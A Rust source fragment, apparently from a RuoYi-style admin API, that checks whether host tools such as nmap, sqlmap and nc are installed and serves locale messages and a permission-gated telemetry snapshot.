/// 探测宿主常见工具缺失列表（供 /business/hostenv/catalog）。
pub async fn probe_missing_tools() -> Vec<String> {
    let tools = [
        "bash",
        "curl",
        "python3",
        "node",
        "git",
        "nmap",
        "sqlmap",
        "nuclei",
        "ffuf",
        "subfinder",
        "httpx",
        "jq",
        "openssl",
        "nc",
    ];
    let mut missing = Vec::new();
    for t in tools {
        if probe_tool(t).await.is_none() {
            missing.push(t.to_string());
        }
    }
    missing
}

pub async fn i18n_locales() -> ApiResp {
    let list: Vec<Value> = LOCALES
        .iter()
        .map(|(code, _)| json!({ "code": code, "name": code }))
        .collect();
    json_ok(RuoYi::ok_data(
        json!({ "default": "zh-CN", "locales": list }),
    ))
}

pub async fn i18n_messages(
    Query(q): Query<HashMap<String, String>>,
    headers: HeaderMap,
) -> ApiResp {
    let lang = q
        .get("lang")
        .cloned()
        .filter(|s| !s.trim().is_empty())
        .or_else(|| {
            headers
                .get("accept-language")
                .and_then(|v| v.to_str().ok())
                .map(|s| s.split(',').next().unwrap_or("zh-CN").to_string())
        })
        .unwrap_or_else(|| "zh-CN".into());
    let (code, messages) = locale_messages(&lang);
    let available: Vec<&str> = LOCALES.iter().map(|(c, _)| *c).collect();
    json_ok(RuoYi::ok_data(
        json!({ "lang": code, "available": available, "messages": messages }),
    ))
}

// ==================== 遥测 ====================

pub async fn telemetry_metrics(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
) -> ApiResp {
    require(&user, "business:task:query")?;
    json_ok(RuoYi::ok_data(state.telemetry.snapshot()))
}

#[allow(dead_code)]
fn _unused(s: &str) -> String {
    mask_key(s)
}
